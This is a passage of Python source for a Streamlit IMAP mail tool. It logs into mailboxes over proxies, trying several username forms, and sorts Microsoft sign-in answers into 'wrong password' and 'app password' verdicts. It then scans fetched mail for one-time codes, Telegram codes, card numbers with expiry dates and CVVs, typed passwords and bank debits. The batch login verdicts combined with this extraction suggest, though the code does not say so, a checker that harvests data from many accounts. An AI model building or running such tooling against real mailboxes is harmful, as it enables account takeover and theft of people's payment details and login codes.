    flags, delim, raw_name = "", "/", s
    if s.startswith("("):
        end_paren = s.find(")")
        if end_paren != -1:
            flags = s[1:end_paren].strip()
            remainder = s[end_paren + 1:].strip()
            parts = remainder.split(None, 1)
            if len(parts) == 2:
                delim = parts[0]
                raw_name = parts[1].strip()
            elif len(parts) == 1:
                raw_name = parts[0].strip()
            else:
                raw_name = ""

    if raw_name.startswith('"') and raw_name.endswith('"') and len(raw_name) >= 2:
        raw_name = raw_name[1:-1].replace('\\"', '"')

    return flags, delim, raw_name

def get_imap_path(selected_ui_folder: str) -> str:
    """UI label -> real IMAP path.

    v13.86: an unknown label used to be returned unchanged, so the renamed
    duplicate label minted by list_folders() ("Sent (2)") was sent to the server
    as a mailbox name and every select() failed. The duplicate suffix is resolved
    back to the raw folder it was minted from, in the same order the labels were
    handed out.
    """
    folder_map = st.session_state.get("folder_map", {})
    if selected_ui_folder in folder_map:
        return folder_map[selected_ui_folder]
    m = _DUP_LABEL_RX.match(selected_ui_folder or "")
    if m:
        base, want = m.group(1), int(m.group(2))
        hits = [raw for raw in folder_map.values() if clean_display_label(raw) == base]
        if 0 < want <= len(hits):
            return hits[want - 1]
    return selected_ui_folder
# @@END 022 IMAP_UTF7


# @@BLOCK 023 FOLDERS deps=022
def list_folders(mail, email_addr: str = "", host_val: str = ""):
    found = set()
    # v13.86: this used to assign [] and threw away everything the connection
    # layer had already logged this run - the proxy-load warning from block 009,
    # the probe outcome, the path note. The panel opened blank on exactly the
    # runs where those lines mattered. Carry the tail instead.
    _carry = st.session_state.get("folder_debug_logs") or []
    st.session_state.folder_debug_logs = list(_carry)[-40:]
    debug_log(f"📧 [TARGET ACCOUNT] Email: '{email_addr}' | Host: '{host_val}'")
    debug_log("🔍 [ENGINE START] Issuing IMAP command: LIST '' '*'")

    try:
        typ, data = mail.list('""', "*")
        debug_log(f"📡 [RESPONSE STATUS] Server Response Code: '{typ}' | Raw Records Count: {len(data) if data else 0}")
        if typ == "OK" and data:
            for idx, item in enumerate(data, 1):
                if not item:
                    continue
                try:
                    s = item.decode("latin1", errors="ignore") if isinstance(item, bytes) else str(item)
                    s = s.strip()
                    debug_log(f"\n  ├─ [Line #{idx} Raw]: {s}")
                    flags, delim, clean_name = parse_imap_list_line(s)
                    flags_lower = flags.lower()

                    if r"\noselect" in flags_lower or r"\nonexistent" in flags_lower:
                        debug_log("  │   └─ ⚠️ FILTERED OUT: Flagged as \\Noselect or \\Nonexistent")
                        continue

                    if clean_name and clean_name not in (".", "/", '""', "''"):
                        decoded_folder = decode_imap_utf7(clean_name)
                        ui_label = clean_display_label(decoded_folder)
                        found.add(decoded_folder)
                        debug_log(f"  │   └─ ✅ ACCEPTED FOLDER: Raw='{decoded_folder}' -> UI='{ui_label}'")
                except Exception as line_ex:
                    debug_log(f"  │   └─ ⚠️ PARSE ERROR: {line_ex}")
                    continue
    except Exception as ex:
        debug_log(f"❌ [EXCEPTION ERROR] Folder enumeration failed: {ex}")

    if not found:
        found.add("INBOX")

    sorted_raw = sorted(list(found), key=lambda x: (0 if x.lower() == "inbox" else 1, clean_display_label(x).lower()))
    folder_map, display_folders, used = {}, [], set()
    for raw_f in sorted_raw:
        label = clean_display_label(raw_f)
        if label in used:
            # v13.40: 'INBOX.Sent' and 'Sent' both clean to 'Sent'; without a
            # suffix the second one silently replaced the first in folder_map.
            base = label
            n = 2
            while label in used:
                label = f"{base} ({n})"
                n += 1
            debug_log(f"  │   └─ ⚠️ DUPLICATE LABEL '{base}' -> renamed '{label}' (raw '{raw_f}')")
        used.add(label)
        folder_map[label] = raw_f
        display_folders.append(label)

    st.session_state.folder_map = folder_map
    save_session_cache()
    return display_folders
# @@END 023 FOLDERS


# @@BLOCK 024 LOGIN deps=023
def connect_and_login(host, port, timeout, proxy_str, users, password, email_addr):
    """Log in on ONE host.  Microsoft hosts go over XOAUTH2 first.

    v13.37: a definitive Microsoft answer (MsTokenRejected.verdict) is no longer
    thrown away.  It raises MsVerdict("WRONG"|"APPASS") so the caller stops
    host-hopping and reports the truth instead of falling through to basic auth
    and labelling a known-wrong password as APPASS.

    Returns an OPEN logged-in mailbox, or raises the last error.
    """
    if _MS_OAUTH_OK and (host or "").lower() in _MS_IMAP_HOSTS:
        try:
            mail, _exists, _claims = _ms_oauth.imap_xoauth2_open(
                email_addr, password, host, _XOAUTH2IMAP4SSL,
                port=port, proxy_str=proxy_str,
                insecure=not _cfg_verify(), attempt_timeout=timeout)
            return mail
        except _ms_oauth.MsTokenTransport:
            pass                              # network blip -> fall through to basic auth
        except _ms_oauth.MsTokenRejected as trej:      # v13.37
            _verdict = getattr(trej, "verdict", "")
            _code = getattr(trej, "code", "?")
            if _verdict == "wrong_password":
                raise MsVerdict("WRONG", f"XOAUTH2 {_code} -> wrong password")
            if _verdict == "need_app_password":
                raise MsVerdict("APPASS", f"XOAUTH2 {_code} -> MFA, app password required")
            # unknown verdict -> fall through to basic auth
        except MsVerdict:
            raise
        except Exception:
            pass

    last_err = None
    for user in users:
        mail = None
        try:
            mail = open_imap(host, port, timeout, proxy_str=proxy_str)
            mail.login(user, password)
            return mail
        except Exception as ex:
            last_err = ex
            if mail:
                try:
                    mail.logout()
                except Exception:
                    pass
            s = str(ex).lower()
            if not _looks_like_auth_error(s) and not _looks_like_app_password_error(s):
                break                          # host-level failure: user is irrelevant
    raise last_err or RuntimeError(f"login failed for {email_addr}")

def open_mail(email_addr, password_val, host_val, timeout=None, proxy_str=None, port=None):
    """Connect + login.  Tries the full address first, then the bare local part,
    because legacy ISP servers authenticate on the local part only.  Microsoft
    hosts are handled over XOAUTH2 inside connect_and_login().

    v13.43: `port` is a real parameter, so the proxy probe is handed the port
    that is about to be dialled instead of re-reading the config and probing a
    different one than the socket then uses.
    """
    if timeout is None:
        timeout = st.session_state.app_config.get("connection_timeout", 15)
    port_val = int(port or st.session_state.app_config.get("imap_port", 993) or 993)
    if proxy_str is None:
        proxy_str = _reader_proxy_str(host_val, port_val)

    # v13.40: try_alt_username was honoured only in the batch path.
    if st.session_state.app_config.get("try_alt_username", True):
        users = username_candidates(email_addr)
    else:
        users = [email_addr]
    return connect_and_login(host_val, port_val, timeout, proxy_str,
                             users, password_val, email_addr)

def resolve_active_host(email_addr: str) -> str:
    """Single source of truth for 'which host is this session bound to'."""
    ov = st.session_state.get("custom_host", "").strip()
    if ov:
        return ov
    mh = st.session_state.get("mb_host", "")
    if mh:
        return mh
    cands = candidate_hosts(email_addr) if email_addr else []
    return cands[0] if cands else ""

def get_active_mail(email_addr, password_val, host_val):
    # v13.40: the key was email:password only, so switching the host override or
    # the port silently reused a socket to the OLD server. Bind host+port too.
    _port = st.session_state.app_config.get("imap_port", 993)
    current_combo = f"{email_addr}:{password_val}@{host_val}:{_port}"
    if st.session_state.get("connected_account_combo") != current_combo or not st.session_state.get("active_mail"):
        if st.session_state.active_mail:
            try:
                st.session_state.active_mail.logout()
            except Exception:
                pass
            st.session_state.active_mail = None

        try:
            st.session_state.active_mail = open_mail(email_addr, password_val, host_val, port=_port)
            st.session_state.connected_account_combo = current_combo
            save_session_cache()
        except Exception as ex:
            st.session_state.active_mail = None
            raise ex
    else:
        try:
            st.session_state.active_mail.noop()
        except Exception:
            try:
                st.session_state.active_mail = open_mail(email_addr, password_val, host_val, port=_port)
                st.session_state.connected_account_combo = current_combo
                save_session_cache()
            except Exception as ex:
                st.session_state.active_mail = None
                raise ex

    return st.session_state.active_mail

def move_message(mail, src_folder_label, mid, dst_folder_label):
    """Correct COPY+DELETE: source folder must be selected for COPY to work."""
    src = encode_imap_utf7(get_imap_path(src_folder_label))
    dst = encode_imap_utf7(get_imap_path(dst_folder_label))

    typ, data = mail.select(f'"{src}"', readonly=False)
    if typ != "OK":
        raise RuntimeError(f"Cannot select source folder '{src_folder_label}': {data}")

    typ, data = mail.copy(mid, f'"{dst}"')
    if typ != "OK":
        raise RuntimeError(f"COPY to '{dst_folder_label}' failed: {typ} {data}")

    mail.store(mid, '+FLAGS', '\\Deleted')
    mail.expunge()
# @@END 024 LOGIN


# @@BLOCK 025 CLASSIFY_CONTENT deps=024
_WORD_RE_CACHE = {}


def _has_word(haystack_lower: str, needles) -> bool:
    """Whole-word/phrase match instead of raw substring.

    v13.40: bare `in` made 'outgoing' a Telegram hit ('tg'), 'shipping' an OTP
    hit ('pin') and 'decode' an OTP hit ('code').
    """
    for needle in needles:
        key = needle
        rx = _WORD_RE_CACHE.get(key)
        if rx is None:
            rx = re.compile(r"(?<![a-z0-9])" + re.escape(needle) + r"(?![a-z0-9])")
            if len(_WORD_RE_CACHE) < 512:
                _WORD_RE_CACHE[key] = rx
        if rx.search(haystack_lower):
            return True
    return False


def is_extortion_spam(subject: str, body: str, frm: str = "") -> bool:
    extortion_keywords = [
        "bitcoin wallet", "transfer me", "deactivate and remove all malware",
        "posted to the public", "recorded all your actions", "trojan",
        "remote control function", "my servers", "pay bitcoin", "ransom"
    ]
    combined = f"{subject} {body} {frm}".lower()
    return _has_word(combined, extortion_keywords)

def detect_specific_categories(subject: str, body: str, frm: str = "", pins=None, cards=None, creds=None) -> List[str]:
    if is_extortion_spam(subject, body, frm):
        return []

    categories = []
    combined = f"{subject} {body} {frm}".lower()
    pins = pins or []
    cards = cards or []
    creds = creds or []

    otp_kws = ["otp", "verification", "verify", "verification code", "auth code", "confirm code", "pin", "security code", "code", "confirmation code"]
    if pins or _has_word(combined, otp_kws):
        categories.append("🔑 OTP / CODE")

    tg_kws = ["telegram", "t.me", "tg", "telegram code", "telegram notification", "telegram alert"]
    if _has_word(combined, tg_kws):
        categories.append("📱 TELEGRAM")

    bl_kws = ["blacklist", "blacklisted", "banned", "blocked", "spam list", "denylist"]
    if _has_word(combined, bl_kws):
        categories.append("🚫 BLACKLIST / BAN")

    card_kws = ["cvv", "exp date", "debit", "bank debit", "online purchase", "card ending", "debited by", "debit alert"]
    if cards or _has_word(combined, card_kws):
        categories.append("💳 CARD / DEBIT")

    gen_bot_kws = ["password reset", "security alert", "mcafee", "credential", "application password", "tracking number", "purchase order", "po #"]
    if creds or (not categories and _has_word(combined, gen_bot_kws)):
        categories.append("🤖 BOT MSG")

    return categories

def extract_pins_and_links(text):
    pins = []
    for m in re.finditer(r'(?i)(code|otp|pin|passcode|verification|verify)[^\d]{0,12}(\d{4,8})', text or ""):
        num = m.group(2)
        if num.startswith(("19", "20")) and len(num) == 4:
            continue
        if num in {"0000", "1234", "1111"}:
            continue
        pins.append(num)
    urls = re.findall(r'https?://[^\s<>"]+|www\.[^\s<>"]+', text or "")
    cleaned_urls = [u for u in urls if not any(x in u.lower() for x in ["w3.org", "schema.org", "apple.com/DTDs"])]
    return list(dict.fromkeys(pins)), list(dict.fromkeys(cleaned_urls))

def _luhn_ok(number: str) -> bool:
    """v13.40: any 16 digits passed as a card. Luhn rejects order IDs."""
    digits = [int(c) for c in number if c.isdigit()]
    if len(digits) < 13 or len(digits) > 19:
        return False
    total, alt = 0, False
    for d in reversed(digits):
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        total += d
        alt = not alt
    return total % 10 == 0


def extract_credentials_and_cards(text):
    card_pattern = r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|3(?:0[0-5]|[68][0-9])[0-9]{11}|6(?:011|5[0-9]{2})[0-9]{12}|(?:[0-9]{4}[ -]?){3}[0-9]{4})\b'
    cards = re.findall(card_pattern, text)
    cleaned_cards = [c.replace(" ", "").replace("-", "") for c in cards]
    cleaned_cards = [c for c in cleaned_cards if _luhn_ok(c)]

    card_exp = re.findall(r'(?i)(?:exp(?:iry|iration)?|valid thru|exp date)\s*[:=]?\s*(\d{2}/\d{2,4})', text)
    card_cvv = re.findall(r'(?i)(?:cvv2?|cvc|security code|cid)\s*[:=]?\s*(\d{3,4})', text)

    formatted_cards = []
    for c in cleaned_cards:
        detail = f"Card: {c}"
        if card_exp:
            detail += f" | EXP: {card_exp[0]}"
        if card_cvv:
            detail += f" | CVV: {card_cvv[0]}"
        formatted_cards.append(detail)

    cred_patterns = re.findall(r'(?i)(?:password|passwd|login|credentials|app password|gift card)\s*[:=]\s*(\S+)', text)

    debit_sources = []
    bank_debits = re.findall(r'(?i)(?:debited by|debit alert|account debited|bank debit|withdrawn from|amt debited)\s*[:=]?\s*([^\n\r,.]+)', text)
    if bank_debits:
        debit_sources.append(f"Bank Debit: {bank_debits[0].strip()}")

    online_debits = re.findall(r'(?i)(?:online purchase|payment to|paid to|merchant|transaction at)\s*[:=]?\s*([^\n\r,.]+)', text)
    if online_debits:
        debit_sources.append(f"Online Purchase Debit: {online_debits[0].strip()}")

    card_debits = re.findall(r'(?i)(?:card ending in|card ending|debit card charged|charged to card)\s*[:=]?\s*([^\n\r,.]+)', text)
    if card_debits:
        debit_sources.append(f"Card Debit Source: {card_debits[0].strip()}")

    orders = re.findall(r'(?i)(?:order confirmation|purchase order|order #|order number|po #)\s*[:=]?\s*([A-Za-z0-9\-]+)', text)
    if orders:
        debit_sources.append(f"Order/PO Ref: {orders[0].strip()}")

    trackings = re.findall(r'(?i)(?:tracking number|tracking #|track your package|tracking id|shipment tracking)\s*[:=]?\s*([A-Za-z0-9\-]+)', text)
    if trackings:
        debit_sources.append(f"Tracking #: {trackings[0].strip()}")

    formatted_cards.extend(debit_sources)

    return list(dict.fromkeys(formatted_cards)), list(dict.fromkeys(cred_patterns))

def clean_boilerplate(text):
    if not text:
        return ""
    patterns = [
        (r"unsubscribe.*?(?:\n|$)", re.IGNORECASE),
        (r"privacy policy.*?(?:\n|$)", re.IGNORECASE),
        (r"confidentiality notice.*?(?:\n\n|$)", re.IGNORECASE),
        (r"this email was sent by.*?(?:\n|$)", re.IGNORECASE)
    ]
    cleaned = text
    for pat, flags in patterns:
        cleaned = re.sub(pat, "", cleaned, flags=flags)
    return cleaned.strip()

def should_blacklist_message(msg, blacklist_input) -> bool:
    if not blacklist_input:
        return False
    blackwords = [w.strip().lower() for w in blacklist_input.split(",") if w.strip()]
    if not blackwords:
        return False
    combined_text = f"{msg.get('subject', '')} {msg.get('body', '')} {msg.get('from', '')}".lower()
    return _has_word(combined_text, blackwords)
# @@END 025 CLASSIFY_CONTENT


# @@BLOCK 026 SEARCH_AND_FETCH deps=025
_IMAP_HEADER_FALLBACK_LIMIT = 1000
_IMAP_NETWORK_ERRORS = (
    socket.timeout, TimeoutError, OSError, imaplib.IMAP4.abort,
)


def _imap_search_id_chunks(message_ids, field_cmd):
    chunk_size = 50 if field_cmd.upper() == "HEADERS" else 250
    for offset in range(0, len(message_ids), chunk_size):
        yield message_ids[offset:offset + chunk_size]


def _imap_sequence_set(message_ids):
    """Compress numeric IMAP sequence IDs into a compact sequence-set string."""
    numbers = sorted({int(message_id) for message_id in message_ids})
    if not numbers:
        return ""
    ranges = []
    start = previous = numbers[0]
    for number in numbers[1:]:
        if number == previous + 1:
            previous = number
            continue
        ranges.append(str(start) if start == previous else f"{start}:{previous}")
        start = previous = number
    ranges.append(str(start) if start == previous else f"{start}:{previous}")
    return ",".join(ranges)


def _imap_batch_fetch_map(fetch_data):
    """Map bulk IMAP FETCH tuples by message sequence number."""
    out = {}
    for item in fetch_data or []:
        if not isinstance(item, tuple) or len(item) < 2:
            continue
        meta = item[0]
        meta_bytes = meta if isinstance(meta, bytes) else str(meta).encode("ascii", errors="ignore")
        match = re.match(rb"\s*(\d+)", meta_bytes)
        if match:
            out[match.group(1)] = item
    return out


def _imap_search_summary(data):
    ids = (data[0] or b"").split() if data else []
    if not ids:
        return "0 IDs"
    sample = b" ".join(ids[:12]).decode("ascii", errors="replace")
    suffix = " ..." if len(ids) > 12 else ""
    return f"{len(ids)} IDs (first: {sample}{suffix})"


def _imap_header_search_candidates(mail, query, clean_query, log_func,
                                   progress_callback=None, mailbox_size=None,
                                   max_candidates=None):
    """Use server-side TEXT as a candidate prefilter, then verify headers only."""
    try:
        typ, data = mail.search(None, "TEXT", f'"{clean_query}"')
    except _IMAP_NETWORK_ERRORS:
        raise
    except Exception as ex:
        log_func(f"  ├─ [HEADERS PREFILTER] Server TEXT search failed: {ex}")
        return None
    if typ != "OK" or not data:
        log_func(f"  ├─ [HEADERS PREFILTER] Server TEXT search unavailable: {typ} {data}")
        return None

    candidate_ids = (data[0] or b"").split()
    if not candidate_ids:
        log_func("  ├─ [HEADERS PREFILTER] Server found no TEXT candidates.")
        return []

    candidate_ids = sorted(set(candidate_ids), key=lambda value: int(value))
    if mailbox_size is not None and any(
        int(message_id) < 1 or int(message_id) > mailbox_size
        for message_id in candidate_ids
    ):
        log_func(f"  ├─ [HEADERS PREFILTER] TEXT returned sequence IDs outside the "
                 f"selected folder's {mailbox_size:,} messages; using bounded folder scan.")
        return None

    original_candidate_count = len(candidate_ids)
    if max_candidates and len(candidate_ids) > max_candidates:
        candidate_ids = candidate_ids[-max_candidates:]
        log_func(f"  ├─ [HEADERS PREFILTER] Limiting verification to the newest "
                 f"{max_candidates:,} of {original_candidate_count:,} candidates.")

    log_func(f"  ├─ [HEADERS PREFILTER] Server narrowed the search to "
             f"{len(candidate_ids)} candidate message(s); verifying headers.")
    if progress_callback:
        progress_callback(
            f"Checking {len(candidate_ids):,} possible header matches..."
        )
    matched_ids = set()
    query_lower = query.lower()

    def _record(mid, payload):
        if payload and _has_word(payload.decode("utf-8", errors="ignore").lower(),
                                 [query_lower]):
            matched_ids.add(mid)

    header_started = time.perf_counter()
    chunks = list(_imap_search_id_chunks(candidate_ids, "HEADERS"))
    for chunk_number, chunk_ids in enumerate(chunks, 1):
        chunk_set = set(chunk_ids)
        fetched = {}
        try:
            typ, fetch_data = mail.fetch(
                _imap_sequence_set(chunk_ids), "(BODY.PEEK[HEADER])"
            )
        except _IMAP_NETWORK_ERRORS:
            raise
        except Exception as ex:
            log_func(f"  ├─ [HEADERS PREFILTER] Header batch fetch failed: {ex}")
            return None
        if typ != "OK":
            log_func(f"  ├─ [HEADERS PREFILTER] Header batch fetch returned {typ}; "
                     "using the bounded fallback.")
            return None

        for item in fetch_data or []:
            if not isinstance(item, tuple) or len(item) < 2:
                continue
            meta = item[0]
            meta_bytes = meta if isinstance(meta, bytes) else str(meta).encode("ascii", errors="ignore")
            seq_match = re.match(rb"\s*(\d+)", meta_bytes)
            if seq_match:
                message_id = seq_match.group(1)
                if message_id in chunk_set:
                    fetched[message_id] = item[1]

        missing_ids = [mid for mid in chunk_ids if mid not in fetched]
        if len(missing_ids) > max(2, len(chunk_ids) // 10):
            log_func(f"  ├─ [HEADERS PREFILTER] Server returned headers for only "
                     f"{len(fetched)}/{len(chunk_ids)} IDs; using bounded folder scan.")
            return None

        for mid in chunk_ids:
            payload = fetched.get(mid)
            if payload is None:
                try:
                    typ, one_data = mail.fetch(mid, "(BODY.PEEK[HEADER])")
                except _IMAP_NETWORK_ERRORS:
                    raise
                except Exception as ex:
                    log_func(f"  ├─ [HEADERS PREFILTER] Could not fetch candidate "
                             f"{mid.decode('ascii', errors='replace')}: {ex}")
                    continue
                if typ == "OK":
                    payload = next(
                        (item[1] for item in (one_data or [])
                         if isinstance(item, tuple) and len(item) >= 2),
                        None,
                    )
            _record(mid, payload)
        if chunk_number == 1 or chunk_number % 10 == 0 or chunk_number == len(chunks):
            checked_count = min(
                chunk_number * 50, len(candidate_ids)
            )
            elapsed = time.perf_counter() - header_started
            log_func(f"  ├─ [HEADERS PREFILTER PROGRESS] {checked_count}/"
                     f"{len(candidate_ids)} candidates checked in "
                     f"{elapsed:.1f}s.")
            if progress_callback:
                progress_callback(
                    f"Checking headers: {checked_count:,}/{len(candidate_ids):,} "
                    f"candidates ({elapsed:.0f}s)"
                )

    ordered_ids = sorted(matched_ids, key=lambda value: int(value))
    log_func(f"  ├─ [HEADERS PREFILTER] Verified {len(ordered_ids)} header match(es) "
             f"from {len(candidate_ids)} candidate(s).")
    return ordered_ids


def _execute_single_imap_search_safely(mail, field_cmd: str, query_term: str,
                                       log_func, progress_callback=None,
                                       mailbox_size=None, max_search_depth=None):
    clean_q = re.sub(r'([\\(){}\"\[\]])', r'\\\1', query_term).strip()
    f_cmd = field_cmd.upper()

    strategies = [] if f_cmd == "HEADERS" else [
        ("Native Raw Unquoted", f'{f_cmd} {clean_q}'),
        ("Native Raw Quoted", f'{f_cmd} "{clean_q}"'),
        ("CHARSET UTF-8 Raw", f'CHARSET UTF-8 {f_cmd} "{clean_q}"'),
    ]
    for strat_name, search_params in strategies:
        log_func(f"  ├─ [SEARCH STRATEGY] Trying: mail.search(None, {repr(search_params)})")
        try:
            typ, data = mail.search(None, search_params)
            if typ == "OK" and data:
                log_func(f"  │   └─ ✅ {strat_name} Successful! "
                         f"Response: {_imap_search_summary(data)}")
                return typ, data
        except Exception as ex:
            log_func(f"  │   └─ ⚠️ {strat_name} Failed: {ex}")

    if f_cmd == "HEADERS":
        header_matches = _imap_header_search_candidates(
            mail, query_term, clean_q, log_func, progress_callback,
            mailbox_size, max_search_depth,
        )
        if header_matches is not None:
            return "OK_FALLBACK", [b" ".join(header_matches)]

    log_func(f"  ├─ [SEARCH STRATEGY 4 - BATCHED SCAN ({f_cmd})] Server native search rejected. Running chunked scan...")
    try:
        typ, data = mail.search(None, "ALL")
        if typ == "OK" and data and data[0]:
            all_ids = (data[0] or b"").split()
            if not all_ids:
                return "OK_FALLBACK", [b""]

            if f_cmd == "HEADERS":
                all_ids = sorted(set(all_ids), key=lambda value: int(value))
            header_limit = (
                max_search_depth if max_search_depth is not None
                else _IMAP_HEADER_FALLBACK_LIMIT
            )
            if f_cmd == "HEADERS" and header_limit and len(all_ids) > header_limit:
                original_count = len(all_ids)
                all_ids = all_ids[-header_limit:]
                log_func(f"  │   └─ ⚠️ Limiting header verification to the newest "
                         f"{header_limit} "
                         f"of {original_count} messages in this folder.")
            log_func(f"  │   └─ 🔍 Batch scanning {len(all_ids)} messages for query '{query_term}' in field '{f_cmd}'...")
            matched_ids = []
            q_lower = query_term.lower()

            header_fields = {
                "SUBJECT": "SUBJECT",
                "FROM": "FROM",
                "TO": "TO",
                "CC": "CC",
                "BCC": "BCC",
            }
            if f_cmd in header_fields:
                fetch_query = f"(BODY.PEEK[HEADER.FIELDS ({header_fields[f_cmd]})])"
            elif f_cmd == "HEADERS":
                fetch_query = "(BODY.PEEK[HEADER])"
            elif f_cmd == "BODY":
                fetch_query = "(BODY.PEEK[TEXT])"
            else:
                fetch_query = "(BODY.PEEK[])"

            chunks = list(_imap_search_id_chunks(all_ids, f_cmd))
            scan_started = time.perf_counter()
            for chunk_number, chunk_ids in enumerate(chunks, 1):
                id_range = _imap_sequence_set(chunk_ids)

                try:
                    fetch_typ, fetch_datas = mail.fetch(id_range, fetch_query)
                    if fetch_typ != "OK":
                        raise RuntimeError(f"FETCH returned {fetch_typ}")
                    if fetch_datas:
                        for item in fetch_datas:
                            if isinstance(item, tuple) and len(item) >= 2:
                                header_str = item[0].decode("utf-8", errors="ignore")
                                content_bytes = item[1].decode("utf-8", errors="ignore")
                                if _has_word(content_bytes.lower(), [q_lower]):
                                    mid_match = re.search(r'^(\d+)', header_str.strip())
                                    if mid_match:
                                        matched_ids.append(mid_match.group(1).encode('utf-8'))
                except _IMAP_NETWORK_ERRORS:
                    raise
                except Exception as chunk_ex:
                    log_func(f"  │   └─ ⚠️ Chunk fetch exception: {chunk_ex}")
                    return "NO", [b""]
                if (f_cmd == "HEADERS" and progress_callback
                        and (chunk_number == 1 or chunk_number % 10 == 0
                             or chunk_number == len(chunks))):
                    checked_count = min(chunk_number * 50, len(all_ids))
                    progress_callback(
                        f"Fallback header scan: {checked_count:,}/{len(all_ids):,} "
                        f"messages ({time.perf_counter() - scan_started:.0f}s)"
                    )

            log_func(f"  │   └─ ✅ Batched Scan Complete! Found {len(matched_ids)} matching message IDs out of {len(all_ids)}.")
            return "OK_FALLBACK", [b" ".join(matched_ids)] if matched_ids else [b""]
    except _IMAP_NETWORK_ERRORS:
        raise
    except Exception as ex4:
        log_func(f"  │   └─ ❌ Batched Scan Exception: {ex4}")

    return "NO", [b""]


def execute_imap_search_safely(mail, field_cmd, query_term: str, log_func,
                               progress_callback=None, mailbox_size=None,
                               max_search_depth=None):
    fields = [field_cmd] if isinstance(field_cmd, str) else field_cmd
    fields = _normalize_search_fields(fields)
    matched_ids = set()
    successful = False

    for field in fields:
        field_started = time.perf_counter()
        log_func(f"  ├─ [FIELD SEARCH] Searching {field} for '{query_term}'")
        typ, data = _execute_single_imap_search_safely(
            mail, field, query_term, log_func, progress_callback,
            mailbox_size, max_search_depth,
        )
        field_elapsed = time.perf_counter() - field_started
        if typ in ("OK", "OK_FALLBACK"):
            successful = True
            if data and data[0]:
                field_ids = (data[0] or b"").split()
                matched_ids.update(field_ids)
                log_func(f"  │   └─ [FIELD TIMING] {field}: {field_elapsed:.2f}s, "
                         f"{len(field_ids)} match(es)")
            else:
                log_func(f"  │   └─ [FIELD TIMING] {field}: {field_elapsed:.2f}s, 0 matches")
        else:
            log_func(f"  │   └─ [FIELD TIMING] {field}: {field_elapsed:.2f}s, search failed")

    ordered_ids = sorted(matched_ids, key=lambda value: int(value))
    return ("OK" if successful else "NO"), [b" ".join(ordered_ids)]


def html_to_text(raw_html: str) -> str:
    """Minimal, dependency-free HTML -> text for HTML-only mail."""
    if not raw_html:
        return ""
    s = re.sub(r"(?is)<(script|style)\b.*?</\1>", " ", raw_html)
    s = re.sub(r"(?i)<br\s*/?>", "\n", s)
    s = re.sub(r"(?i)</(p|div|tr|li|h[1-6])>", "\n", s)
    s = re.sub(r"(?s)<[^>]+>", " ", s)
    s = html.unescape(s)
    s = re.sub(r"[ \t\xa0]+", " ", s)
    s = re.sub(r"\n{3,}", "\n\n", s)
    return s.strip()


def _part_text(part) -> str:
    try:
        payload = part.get_payload(decode=True)
        if not payload:
            return ""
        return payload.decode(part.get_content_charset() or "utf-8", errors="ignore")
    except Exception:
        return ""


def _parse_imap_message(raw_msg_bytes, mid, folder_label, flags_str, load_body=True):
    msg = message_from_bytes(raw_msg_bytes)
    subject = decode_hdr(msg.get("Subject", ""))
    frm = decode_hdr(msg.get("From", ""))
    to_hdr = decode_hdr(msg.get("To", ""))
    date_val = decode_hdr(msg.get("Date", ""))
    body_text, html_text = "", ""
    if load_body:
        if msg.is_multipart():
            for part in msg.walk():
                ctype = part.get_content_type()
                if ctype == "text/plain" and not body_text:
                    body_text = _part_text(part)
                elif ctype == "text/html" and not html_text:
                    html_text = _part_text(part)
        else:
            _single = _part_text(msg)
            if msg.get_content_type() == "text/html":
                html_text = _single
            else:
                body_text = _single
        if not body_text.strip() and html_text:
            body_text = html_to_text(html_text)

    if load_body:
        _extortion = is_extortion_spam(subject, body_text, frm)
        cleaned_body = clean_boilerplate(body_text)
        pins, links = extract_pins_and_links(body_text)
        if st.session_state.get("otp_regex_chk", True):
            cards, creds = extract_credentials_and_cards(body_text)
        else:
            cards, creds = [], []
        detected_categories = detect_specific_categories(
            subject, body_text, frm, pins, cards, creds
        )
        if _extortion and "🕵️ EXTORTION / RANSOM" not in detected_categories:
            detected_categories.append("🕵️ EXTORTION / RANSOM")
    else:
        cleaned_body = ""
        pins, links, cards, creds, detected_categories = [], [], [], [], []

    return {
        "id": mid.decode() if isinstance(mid, bytes) else str(mid),
        "folder": folder_label,
        "from": frm,
        "to": to_hdr,
        "subject": subject,
        "date": date_val,
        "is_read": "\\Seen" in str(flags_str),
        "is_bot": len(detected_categories) > 0,
        "categories": detected_categories,
        "body": cleaned_body,
        "body_raw": body_text,
        "pins": pins,
        "links": links,
        "cards": cards,
        "creds": creds,
        "raw": raw_msg_bytes,
        "flags": str(flags_str),
        "size_bytes": len(raw_msg_bytes) if load_body else 0,
        "body_loaded": bool(load_body),
    }


_SOCKET_DEAD = (*_IMAP_NETWORK_ERRORS, imaplib.IMAP4.error)


def fetch_messages_paginated(mail, email_addr, password_val, host_val, target_folders: List[str],
                            search_query: str = "", search_field: str = "TEXT", mode: str = "SEARCH",
                            page_size: int = 15, page_number: int = 1, sort_order: str = "Newest First",
                            log_target: str = "DEBUG", defer_search_bodies: bool = False,
                            progress_callback=None, max_search_depth=None,
                            precomputed_matches=None, match_ids_out=None):
    if log_target == "SEARCH":
        st.session_state.search_diag_logs = []
        log_func = search_log
    elif log_target == "OTP":
        st.session_state.otp_diag_logs = []
        log_func = otp_log
    else:
        log_func = debug_log
        st.session_state.folder_debug_logs = []

    messages = []
    start_time = time.time()

    def _reconnect():
        try:
            mail.logout()
        except Exception:
            pass
        fresh = open_mail(email_addr, password_val, host_val)
        try:
            _p = int(st.session_state.app_config.get("imap_port", 993) or 993)
            st.session_state.active_mail = fresh
            st.session_state.connected_account_combo = f"{email_addr}:{password_val}@{host_val}:{_p}"
        except Exception:
            pass
        return fresh

    clean_query = search_query.strip()
    log_func(f"⚙️ [ENGINE INIT] Mode: '{mode}' | Target Folders ({len(target_folders)}): {target_folders}")
    log_func(f"🔎 [SEARCH SPECS] Query: '{clean_query}' | Search Field: '{search_field}' | Page: {page_number} | Page Size: {page_size}")

    total_matched_all_folders = 0

    _cache_pause()
    try:
        collected = []
        if precomputed_matches is not None:
            collected = list(precomputed_matches)
            log_func(f"📌 [CACHED SEARCH] Reusing {len(collected):,} previously found IDs; "
                     f"loading page {page_number} only.")
            if progress_callback:
                progress_callback(
                    f"Using {len(collected):,} saved matches; loading page {page_number}"
                )
        for folder_index, f_label in enumerate(
            target_folders if precomputed_matches is None else [], 1
        ):
            folder_progress = (
                lambda message: progress_callback(f"{f_label}: {message}")
                if progress_callback else None
            )
            if progress_callback:
                progress_callback(
                    f"Searching folder {folder_index}/{len(target_folders)}: {f_label}"
                )
            real_imap_folder = get_imap_path(f_label)
